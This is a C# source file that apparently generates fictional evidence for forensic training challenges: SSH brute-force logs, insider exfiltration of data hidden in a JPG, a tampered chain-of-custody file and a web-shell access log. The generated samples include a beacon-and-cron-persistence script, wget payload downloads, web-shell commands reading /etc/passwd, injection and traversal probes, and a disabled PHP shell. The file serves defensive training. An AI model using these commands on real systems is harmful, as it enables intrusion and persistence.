using System.Buffers.Binary;
using System.IO.Compression;
using System.Security.Cryptography;
using System.Text;
using GhostTrace.Api.Services.Reports;

namespace GhostTrace.Api.Services.Challenges;

public enum ArtifactKind { Log, Evidence }

public sealed record ChallengeArtifact(string FileName, byte[] Content, ArtifactKind Kind, string Description, DateTime LastModified)
{
    public string Sha256 => Convert.ToHexString(SHA256.HashData(Content)).ToLowerInvariant();
}

/// <summary>
/// Challenge senaryolarının dosyalarını deterministik olarak üretir.
/// TÜM VERİLER KURGUSALDIR (örnek veri). Kişi, kurum ve IP adresleri hayalidir.
/// </summary>
public static class ChallengeArtifacts
{
    private static readonly Lazy<Dictionary<string, List<ChallengeArtifact>>> Cache = new(BuildAll);

    public static IReadOnlyList<ChallengeArtifact> For(string challengeId) =>
        Cache.Value.TryGetValue(challengeId, out var list) ? list : [];

    private static Dictionary<string, List<ChallengeArtifact>> BuildAll() => new()
    {
        ["night-owl"] = NightOwl(),
        ["silent-exfil"] = SilentExfil(),
        ["broken-chain"] = BrokenChain(),
        ["web-shell"] = WebShell(),
    };

    private static DateTime Utc(int y, int mo, int d, int h, int mi, int s) => new(y, mo, d, h, mi, s, DateTimeKind.Utc);
    private static byte[] Utf8(string s) => new UTF8Encoding(false).GetBytes(s);

    // =====================================================================================
    // 1) NIGHT OWL — Linux SSH brute-force ve arka kapı hesabı
    // =====================================================================================
    public const string NightOwlAttackerIp = "185.220.101.47";
    public const int NightOwlFailedAttempts = 37;

    private static List<ChallengeArtifact> NightOwl()
    {
        var sb = new StringBuilder();
        var pid = 1800;
        void L(DateTime t, string proc, string msg, bool withPid = true) =>
            sb.Append(FormattableString.Invariant($"{t:MMM} {t.Day,2} {t:HH:mm:ss} web-prod-01 {proc}{(withPid ? $"[{pid++}]" : "")}: {msg}\n"));

        var day1 = Utc(2026, 11, 2, 0, 0, 0);
        L(day1.AddHours(6).AddMinutes(25), "CRON", "(root) CMD (cd / && run-parts --report /etc/cron.hourly)");
        L(day1.AddHours(9).AddMinutes(2).AddSeconds(11), "sshd", "Accepted publickey for deploy from 10.0.0.15 port 51234 ssh2: RSA SHA256:q3Zk2vO0nXbL");
        L(day1.AddHours(9).AddMinutes(2).AddSeconds(11), "sshd", "pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)");
        L(day1.AddHours(9).AddMinutes(4), "sudo", "  deploy : TTY=pts/0 ; PWD=/srv/app ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx");
        L(day1.AddHours(10).AddMinutes(12).AddSeconds(3), "sshd", "Failed password for deploy from 10.0.0.15 port 51302 ssh2");
        L(day1.AddHours(10).AddMinutes(12).AddSeconds(9), "sshd", "Failed password for deploy from 10.0.0.15 port 51302 ssh2");
        L(day1.AddHours(10).AddMinutes(12).AddSeconds(15), "sshd", "Accepted password for deploy from 10.0.0.15 port 51302 ssh2");
        L(day1.AddHours(12).AddMinutes(30), "CRON", "(root) CMD (/usr/local/bin/backup.sh --daily)");
        L(day1.AddHours(14).AddMinutes(41).AddSeconds(54), "sshd", "Accepted publickey for e.sahin from 10.0.0.31 port 49822 ssh2: ED25519 SHA256:Fx81kq");
        L(day1.AddHours(14).AddMinutes(43), "sudo", "  e.sahin : TTY=pts/1 ; PWD=/home/e.sahin ; USER=root ; COMMAND=/usr/bin/apt-get update");
        L(day1.AddHours(17).AddMinutes(58).AddSeconds(2), "sshd", "pam_unix(sshd:session): session closed for user deploy");
        L(day1.AddHours(18).AddMinutes(5), "sshd", "pam_unix(sshd:session): session closed for user e.sahin");

        // Saldırı: 3 Kasım 02:13 – 02:21, 37 başarısız deneme
        var users = new[] { "root", "admin", "test", "oracle", "ubuntu", "postgres", "backup" };
        var invalid = new HashSet<string> { "admin", "test", "oracle", "ubuntu" };
        var t = Utc(2026, 11, 3, 2, 13, 5);
        var rnd = new Random(20261103);
        for (var i = 0; i < NightOwlFailedAttempts; i++)
        {
            var u = users[i % users.Length];
            L(t, "sshd", $"Failed password for {(invalid.Contains(u) ? "invalid user " : "")}{u} from {NightOwlAttackerIp} port {40000 + rnd.Next(1, 25000)} ssh2");
            t = t.AddSeconds(rnd.Next(9, 18));
        }
        // t ≈ 02:21:xx
        var success = Utc(2026, 11, 3, 2, 22, 41);
        L(success, "sshd", $"Accepted password for backup from {NightOwlAttackerIp} port 40022 ssh2");
        L(success, "sshd", "pam_unix(sshd:session): session opened for user backup(uid=34) by (uid=0)");
        L(Utc(2026, 11, 3, 2, 24, 10), "sudo", $"  backup : TTY=pts/0 ; PWD=/var/backups ; USER=root ; COMMAND=/usr/bin/wget http://{NightOwlAttackerIp}/x.sh -O /tmp/.x.sh");
        L(Utc(2026, 11, 3, 2, 24, 33), "sudo", "  backup : TTY=pts/0 ; PWD=/var/backups ; USER=root ; COMMAND=/bin/bash /tmp/.x.sh");
        L(Utc(2026, 11, 3, 2, 25, 2), "useradd", "new user: name=sysupd, UID=0, GID=0, home=/home/sysupd, shell=/bin/bash, from=/dev/pts/0");
        L(Utc(2026, 11, 3, 2, 25, 40), "passwd", "pam_unix(passwd:chauthtok): password changed for sysupd");
        L(Utc(2026, 11, 3, 2, 31, 15), "sshd", $"Disconnected from user backup {NightOwlAttackerIp} port 40022");
        L(Utc(2026, 11, 3, 2, 31, 15), "sshd", "pam_unix(sshd:session): session closed for user backup");
        L(Utc(2026, 11, 3, 9, 1, 44), "sshd", "Accepted publickey for deploy from 10.0.0.15 port 52011 ssh2: RSA SHA256:q3Zk2vO0nXbL");
        L(Utc(2026, 11, 3, 9, 1, 44), "sshd", "pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)");
        L(Utc(2026, 11, 3, 9, 7, 0), "sudo", "  deploy : TTY=pts/0 ; PWD=/srv/app ; USER=root ; COMMAND=/usr/bin/tail -n 200 /var/log/auth.log");

        var script = "#!/bin/bash\n# ÖRNEK VERİ - kurgusal zararlı betik içeriği (etkisiz)\necho 'sysupd:x:0:0::/home/sysupd:/bin/bash' >> /etc/passwd.bak\n" +
                     "curl -s http://185.220.101.47/beacon?h=$(hostname) > /dev/null\n# crontab persistence\n" +
                     "(crontab -l; echo '*/10 * * * * /tmp/.x.sh') | crontab -\n";

        return
        [
            new("auth.log", Utf8(sb.ToString()), ArtifactKind.Log, "web-prod-01 sunucusunun /var/log/auth.log kopyası", Utc(2026, 11, 3, 9, 7, 0)),
            new(".x.sh", Utf8(script), ArtifactKind.Evidence, "/tmp dizininde bulunan gizli betik (çalıştırılmaz, yalnızca incelenir)", Utc(2026, 11, 3, 2, 24, 12)),
        ];
    }

    // =====================================================================================
    // 2) SILENT EXFIL — Windows içeriden veri sızdırma, JPG kılığında ZIP
    // =====================================================================================
    private static List<ChallengeArtifact> SilentExfil()
    {
        var csv = new StringBuilder("TimeCreated,EventID,Level,Computer,Account,IpAddress,Message\n");
        void E(DateTime t, int id, string acct, string ip, string msg, string level = "Information") =>
            csv.Append(FormattableString.Invariant($"{t:yyyy-MM-dd HH:mm:ss},{id},{level},FIN-WS-07,{acct},{ip},\"{msg.Replace("\"", "\"\"")}\"\n"));

        var d = Utc(2026, 11, 5, 0, 0, 0);
        E(d.AddHours(8).AddMinutes(51), 4624, "a.demir", "10.10.4.15", "An account was successfully logged on. Logon Type: 2");
        E(d.AddHours(8).AddMinutes(58), 4624, "m.kaya", "10.10.4.22", "An account was successfully logged on. Logon Type: 2");
        E(d.AddHours(9).AddMinutes(14), 4663, "a.demir", "10.10.4.15", @"An attempt was made to access an object. Object Name: \\FS01\Finance\invoices_2026.xlsx Accesses: ReadData");
        E(d.AddHours(10).AddMinutes(2), 4624, "s.yilmaz", "10.10.4.31", "An account was successfully logged on. Logon Type: 3");
        E(d.AddHours(11).AddMinutes(37), 4663, "m.kaya", "10.10.4.22", @"An attempt was made to access an object. Object Name: \\FS01\Finance\travel_policy.pdf Accesses: ReadData");
        E(d.AddHours(13).AddMinutes(20), 4663, "s.yilmaz", "10.10.4.31", @"An attempt was made to access an object. Object Name: \\FS01\HR\leave_requests.xlsx Accesses: ReadData");
        E(d.AddHours(17).AddMinutes(45), 4634, "a.demir", "10.10.4.15", "An account was logged off.");
        E(d.AddHours(18).AddMinutes(2), 4634, "m.kaya", "10.10.4.22", "An account was logged off.");
        E(d.AddHours(18).AddMinutes(30), 4634, "s.yilmaz", "10.10.4.31", "An account was logged off.");
        // Gece etkinliği
        E(d.AddHours(23).AddMinutes(46).AddSeconds(5), 4625, "administrator", "10.10.4.22", "An account failed to log on. Failure Reason: Unknown user name or bad password.", "Warning");
        E(d.AddHours(23).AddMinutes(46).AddSeconds(31), 4625, "administrator", "10.10.4.22", "An account failed to log on. Failure Reason: Unknown user name or bad password.", "Warning");
        E(d.AddHours(23).AddMinutes(47).AddSeconds(12), 4624, "m.kaya", "10.10.4.22", "An account was successfully logged on. Logon Type: 10 (RemoteInteractive)");
        E(d.AddHours(23).AddMinutes(49).AddSeconds(3), 4672, "m.kaya", "10.10.4.22", "Special privileges assigned to new logon. Privileges: SeBackupPrivilege SeRestorePrivilege");
        E(d.AddHours(23).AddMinutes(52).AddSeconds(30), 4663, "m.kaya", "10.10.4.22", @"An attempt was made to access an object. Object Name: \\FS01\Finance\Q4_budget.xlsx Accesses: ReadData");
        E(d.AddHours(23).AddMinutes(53).AddSeconds(10), 4663, "m.kaya", "10.10.4.22", @"An attempt was made to access an object. Object Name: \\FS01\Finance\customers.csv Accesses: ReadData");
        E(d.AddHours(23).AddMinutes(58).AddSeconds(44), 4688, "m.kaya", "10.10.4.22", @"A new process has been created. New Process Name: C:\Program Files\7-Zip\7z.exe Command Line: 7z.exe a -tzip C:\Users\m.kaya\Pictures\holiday_photo.jpg Q4_budget.xlsx customers.csv");
        E(Utc(2026, 11, 6, 0, 14, 20), 5145, "m.kaya", "10.10.4.22", @"A network share object was checked. Share Name: \\10.10.9.200\upload Relative Target Name: holiday_photo.jpg");
        E(Utc(2026, 11, 6, 0, 31, 5), 1102, "m.kaya", "10.10.4.22", "The audit log was cleared. Subject: Account Name: m.kaya", "Warning");
        E(Utc(2026, 11, 6, 0, 33, 40), 4634, "m.kaya", "10.10.4.22", "An account was logged off.");
        E(Utc(2026, 11, 6, 8, 49, 0), 4624, "a.demir", "10.10.4.15", "An account was successfully logged on. Logon Type: 2");

        // JPG uzantılı ZIP arşivi
        byte[] zipBytes;
        using (var ms = new MemoryStream())
        {
            using (var zip = new ZipArchive(ms, ZipArchiveMode.Create, leaveOpen: true))
            {
                var budget = zip.CreateEntry("Q4_budget.xlsx", CompressionLevel.Optimal);
                budget.LastWriteTime = new DateTimeOffset(2026, 11, 5, 23, 57, 58, TimeSpan.Zero);
                using (var w = new StreamWriter(budget.Open()))
                    w.Write("ÖRNEK VERİ — kurgusal bütçe tablosu\nKalem;Q4 Bütçe (TL)\nAr-Ge;4.250.000\nPazarlama;1.900.000\nGizli Proje KESTREL;7.800.000\n");
                var customers = zip.CreateEntry("customers.csv", CompressionLevel.Optimal);
                customers.LastWriteTime = new DateTimeOffset(2026, 11, 5, 23, 58, 2, TimeSpan.Zero);
                using (var w = new StreamWriter(customers.Open()))
                {
                    w.Write("# ÖRNEK VERİ - tüm kayıtlar kurgusaldır\nid,ad,sehir,segment\n");
                    string[] names = ["Deniz Arı", "Kerem Toprak", "Nehir Ay", "Umut Kaya", "Ece Yıldız", "Bora Er", "Defne Su", "Mert Can"];
                    for (var i = 0; i < 40; i++) w.Write($"C-{1000 + i},{names[i % names.Length]},{(i % 3 == 0 ? "İstanbul" : i % 3 == 1 ? "Ankara" : "İzmir")},{(i % 4 == 0 ? "Kurumsal" : "Bireysel")}\n");
                }
            }
            zipBytes = ms.ToArray();
        }

        return
        [
            new("FIN-WS-07_Security.csv", Utf8(csv.ToString()), ArtifactKind.Log, "FIN-WS-07 iş istasyonundan dışa aktarılmış Windows Security olay günlüğü (CSV)", Utc(2026, 11, 6, 9, 0, 0)),
            new("holiday_photo.jpg", zipBytes, ArtifactKind.Evidence, "m.kaya kullanıcısının Pictures klasöründe bulunan 'tatil fotoğrafı'", Utc(2026, 11, 5, 23, 58, 44)),
        ];
    }

    // =====================================================================================
    // 3) BROKEN CHAIN — delil zinciri ve kurcalanmış dosya
    // =====================================================================================
    public static readonly string BrokenChainOriginalBadgeCsv = BuildBadgeCsv(tampered: false);
    public static readonly string BrokenChainTamperedBadgeCsv = BuildBadgeCsv(tampered: true);

    private static string BuildBadgeCsv(bool tampered)
    {
        var sb = new StringBuilder("# ÖRNEK VERİ - kurgusal kart geçiş kayıtları\ntimestamp,badge_id,employee,door,result\n");
        sb.Append("2026-11-07 08:12:44,E-1007,Kaan Ateş,MAIN-ENTRANCE,GRANTED\n");
        sb.Append("2026-11-07 08:25:10,E-1042,Selin Aydın,MAIN-ENTRANCE,GRANTED\n");
        sb.Append("2026-11-07 08:31:55,E-1019,Burak Çelik,MAIN-ENTRANCE,GRANTED\n");
        sb.Append("2026-11-07 09:02:13,E-1007,Kaan Ateş,SERVER-ROOM,GRANTED\n");
        sb.Append("2026-11-07 11:47:30,E-1019,Burak Çelik,ARCHIVE,DENIED\n");
        sb.Append("2026-11-07 12:15:02,E-1042,Selin Aydın,CAFETERIA,GRANTED\n");
        sb.Append("2026-11-07 17:58:41,E-1007,Kaan Ateş,MAIN-ENTRANCE,EXIT\n");
        sb.Append(tampered
            ? "2026-11-07 18:41:07,E-1042,Selin Aydın,SERVER-ROOM,GRANTED\n"
            : "2026-11-07 22:41:07,E-1042,Selin Aydın,SERVER-ROOM,GRANTED\n");
        sb.Append("2026-11-07 18:55:19,E-1019,Burak Çelik,MAIN-ENTRANCE,EXIT\n");
        sb.Append("2026-11-07 23:06:52,E-1042,Selin Aydın,MAIN-ENTRANCE,EXIT\n");
        return sb.ToString();
    }

    private static List<ChallengeArtifact> BrokenChain()
    {
        // Sözleşme PDF'i: kendi PDF yazıcımızla üretilen geçerli bir PDF
        var pdf = new PdfDocumentWriter { Title = "Sözleşme (ÖRNEK)", Author = "Kurgusal A.Ş.", CreationDate = Utc(2026, 11, 1, 14, 0, 0) };
        pdf.AddPage();
        pdf.Text(60, 90, "HİZMET SÖZLEŞMESİ — ÖRNEK VERİ", PdfFont.Bold, 16);
        pdf.Text(60, 120, "Taraflar: Kurgusal Teknoloji A.Ş. ile Hayali Veri Merkezi Ltd.", PdfFont.Regular, 10);
        pdf.Text(60, 136, "Konu: Sunucu odası bakım ve erişim hizmetleri.", PdfFont.Regular, 10);
        pdf.Text(60, 152, "İmza tarihi: 2026-11-01", PdfFont.Regular, 10);
        pdf.Text(60, 200, "Bu belge eğitim amaçlı üretilmiştir.", PdfFont.Regular, 9, PdfColor.Hex("6B7280"));
        var contract = pdf.Build();

        var png = PngWriter.Create(96, 64, (x, y) =>
        {
            // Kurgusal CCTV karesi: koyu arka plan + kapı silueti + zaman bandı
            var door = x is > 34 and < 62 && y > 12;
            var band = y < 8;
            return band ? ((byte)20, (byte)184, (byte)166) : door ? ((byte)70, (byte)80, (byte)96) : ((byte)(18 + (x + y) % 7), (byte)24, (byte)38);
        });

        var door = new StringBuilder();
        door.Append("2026-11-07 08:12:45 [INFO] door=MAIN-ENTRANCE badge=E-1007 user=k.ates action=OPEN\n");
        door.Append("2026-11-07 08:25:11 [INFO] door=MAIN-ENTRANCE badge=E-1042 user=s.aydin action=OPEN\n");
        door.Append("2026-11-07 09:02:14 [INFO] door=SERVER-ROOM badge=E-1007 user=k.ates action=OPEN\n");
        door.Append("2026-11-07 11:47:31 [WARN] door=ARCHIVE badge=E-1019 user=b.celik action=DENIED\n");
        door.Append("2026-11-07 22:41:09 [INFO] door=SERVER-ROOM badge=E-1042 user=s.aydin action=OPEN\n");
        door.Append("2026-11-07 22:41:39 [WARN] door=SERVER-ROOM sensor=held-open duration=30s\n");
        door.Append("2026-11-07 23:06:53 [INFO] door=MAIN-ENTRANCE badge=E-1042 user=s.aydin action=EXIT\n");
        var doorBytes = Utf8(door.ToString());

        var original = Utf8(BrokenChainOriginalBadgeCsv);
        var tampered = Utf8(BrokenChainTamperedBadgeCsv);
        string H(byte[] b) => Convert.ToHexString(SHA256.HashData(b)).ToLowerInvariant();

        var manifest = new StringBuilder();
        manifest.Append("DELİL ZİNCİRİ TUTANAĞI (CHAIN OF CUSTODY) — ÖRNEK VERİ\n");
        manifest.Append("Vaka: Sunucu odası yetkisiz erişim\nEl koyan: Kurgusal Memur K. Ören  |  Tarih: 2026-11-08 10:15 UTC\n");
        manifest.Append("Algoritma: SHA-256\n\n");
        manifest.Append($"{H(contract)}  contract_signed.pdf\n");
        manifest.Append($"{H(png)}  cctv_frame_0412.png\n");
        manifest.Append($"{H(original)}  badge_access.csv\n");
        manifest.Append($"{H(doorBytes)}  door_controller.log\n");
        manifest.Append("\nNot: Dosyalar el konulduğu anda hash'lenmiş ve mühürlü kutuya konmuştur.\n");

        return
        [
            new("custody_manifest.txt", Utf8(manifest.ToString()), ArtifactKind.Evidence, "El koyma anında kaydedilen SHA-256 değerleri", Utc(2026, 11, 8, 10, 15, 0)),
            new("contract_signed.pdf", contract, ArtifactKind.Evidence, "Hizmet sözleşmesi", Utc(2026, 11, 1, 14, 0, 0)),
            new("cctv_frame_0412.png", png, ArtifactKind.Evidence, "Sunucu odası kamerasından alınan kare", Utc(2026, 11, 7, 22, 41, 10)),
            new("badge_access.csv", tampered, ArtifactKind.Evidence, "Kart geçiş sistemi dışa aktarımı (incelemeye sonradan teslim edildi)", Utc(2026, 11, 9, 16, 20, 0)),
            new("door_controller.log", doorBytes, ArtifactKind.Log, "Kapı kontrol ünitesinin bağımsız olay günlüğü", Utc(2026, 11, 8, 0, 0, 0)),
        ];
    }

    public static string BrokenChainTamperedHashPrefix =>
        Convert.ToHexString(SHA256.HashData(Utf8(BrokenChainTamperedBadgeCsv))).ToLowerInvariant()[..8];

    // =====================================================================================
    // 4) WEB SHELL — Apache erişim günlüğü
    // =====================================================================================
    private static List<ChallengeArtifact> WebShell()
    {
        var sb = new StringBuilder();
        var rnd = new Random(20261109);
        void A(DateTime t, string ip, string req, int status, int size, string ua, string referer = "-") =>
            sb.Append(FormattableString.Invariant($"{ip} - - [{t:dd/MMM/yyyy:HH:mm:ss} +0000] \"{req} HTTP/1.1\" {status} {size} \"{referer}\" \"{ua}\"\n"));

        const string browser = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36";
        const string attacker = "45.155.205.233";
        string[] pages = ["/", "/products", "/products/42", "/about", "/contact", "/static/app.css", "/static/logo.png", "/blog/2026/10/release"];
        string[] clients = ["88.230.14.7", "78.186.52.110", "176.88.31.9", "95.70.222.41"];

        var t = Utc(2026, 11, 8, 20, 0, 0);
        for (var i = 0; i < 60; i++)
        {
            A(t, clients[i % clients.Length], $"GET {pages[rnd.Next(pages.Length)]}", 200, rnd.Next(800, 24000), browser);
            t = t.AddSeconds(rnd.Next(60, 240));
        }

        // Keşif: Nikto taraması
        const string nikto = "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:Port Check)";
        string[] probes = ["/admin/", "/phpmyadmin/", "/.env", "/backup.zip", "/wp-login.php", "/config.php.bak", "/.git/HEAD",
                           "/server-status", "/cgi-bin/test.cgi", "/upload.php", "/uploads/", "/index.php?id=1'%20or%20'1'='1", "/../../etc/passwd"];
        t = Utc(2026, 11, 9, 1, 10, 2);
        foreach (var p in probes)
        {
            var status = p is "/upload.php" or "/uploads/" ? 200 : p.StartsWith("/index.php") ? 500 : 404;
            A(t, attacker, $"GET {p}", status, status == 404 ? 196 : 1432, nikto);
            t = t.AddSeconds(rnd.Next(4, 11));
        }

        // Yükleme ve web shell
        A(Utc(2026, 11, 9, 1, 13, 51), attacker, "GET /upload.php", 200, 1432, browser);
        A(Utc(2026, 11, 9, 1, 14, 22), attacker, "POST /upload.php", 200, 88, browser, "http://shop.example.test/upload.php");
        A(Utc(2026, 11, 9, 1, 15, 3), attacker, "GET /uploads/img_2291.php?cmd=whoami", 200, 9, browser);
        A(Utc(2026, 11, 9, 1, 15, 21), attacker, "GET /uploads/img_2291.php?cmd=id", 200, 54, browser);
        A(Utc(2026, 11, 9, 1, 16, 2), attacker, "GET /uploads/img_2291.php?cmd=cat%20/etc/passwd", 200, 1874, browser);
        A(Utc(2026, 11, 9, 1, 17, 40), attacker, "GET /uploads/img_2291.php?cmd=wget%20http://45.155.205.233/m.sh%20-O%20/tmp/m.sh", 200, 0, browser);
        A(Utc(2026, 11, 9, 1, 18, 5), attacker, "GET /uploads/img_2291.php?cmd=ls%20-la%20/var/www", 200, 912, browser);

        t = Utc(2026, 11, 9, 8, 30, 0);
        for (var i = 0; i < 25; i++)
        {
            A(t, clients[(i + 1) % clients.Length], $"GET {pages[rnd.Next(pages.Length)]}", 200, rnd.Next(800, 24000), browser);
            t = t.AddSeconds(rnd.Next(60, 300));
        }

        var shell = "<?php\n// ÖRNEK VERİ - etkisizleştirilmiş web shell örneği (yalnızca inceleme amaçlı)\n" +
                    "// if(isset($_GET['cmd'])) { system($_GET['cmd']); }\necho 'disabled';\n?>\n";

        return
        [
            new("access.log", Utf8(sb.ToString()), ArtifactKind.Log, "shop.example.test Apache erişim günlüğü", Utc(2026, 11, 9, 10, 0, 0)),
            new("img_2291.php", Utf8(shell), ArtifactKind.Evidence, "/var/www/uploads altında bulunan dosya (etkisizleştirilmiş kopya)", Utc(2026, 11, 9, 1, 14, 22)),
        ];
    }
}

/// <summary>Bağımlılıksız PNG kodlayıcı: IHDR/IDAT/IEND parçaları, CRC-32 ve zlib sıkıştırma.</summary>
public static class PngWriter
{
    private static readonly uint[] CrcTable = BuildCrcTable();

    private static uint[] BuildCrcTable()
    {
        var table = new uint[256];
        for (uint n = 0; n < 256; n++)
        {
            var c = n;
            for (var k = 0; k < 8; k++) c = (c & 1) != 0 ? 0xEDB88320u ^ (c >> 1) : c >> 1;
            table[n] = c;
        }
        return table;
    }

    public static uint Crc32(ReadOnlySpan<byte> data, uint crc = 0xFFFFFFFFu)
    {
        foreach (var b in data) crc = CrcTable[(crc ^ b) & 0xFF] ^ (crc >> 8);
        return crc;
    }

    public static byte[] Create(int width, int height, Func<int, int, (byte r, byte g, byte b)> pixel)
    {
        using var ms = new MemoryStream();
        ms.Write([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]);

        var ihdr = new byte[13];
        BinaryPrimitives.WriteUInt32BigEndian(ihdr, (uint)width);
        BinaryPrimitives.WriteUInt32BigEndian(ihdr.AsSpan(4), (uint)height);
        ihdr[8] = 8;  // bit depth
        ihdr[9] = 2;  // RGB
        WriteChunk(ms, "IHDR", ihdr);

        var raw = new byte[height * (1 + width * 3)];
        var p = 0;
        for (var y = 0; y < height; y++)
        {
            raw[p++] = 0; // filtre: None
            for (var x = 0; x < width; x++)
            {
                var (r, g, b) = pixel(x, y);
                raw[p++] = r; raw[p++] = g; raw[p++] = b;
            }
        }
        using (var z = new MemoryStream())
        {
            using (var zs = new ZLibStream(z, CompressionLevel.Optimal, leaveOpen: true)) zs.Write(raw);
            WriteChunk(ms, "IDAT", z.ToArray());
        }
        WriteChunk(ms, "IEND", []);
        return ms.ToArray();
    }

    private static void WriteChunk(Stream s, string type, byte[] data)
    {
        Span<byte> len = stackalloc byte[4];
        BinaryPrimitives.WriteUInt32BigEndian(len, (uint)data.Length);
        s.Write(len);
        var typeBytes = Encoding.ASCII.GetBytes(type);
        s.Write(typeBytes);
        s.Write(data);
        var crc = Crc32(data, Crc32(typeBytes)) ^ 0xFFFFFFFFu;
        Span<byte> crcBytes = stackalloc byte[4];
        BinaryPrimitives.WriteUInt32BigEndian(crcBytes, crc);
        s.Write(crcBytes);
    }
}
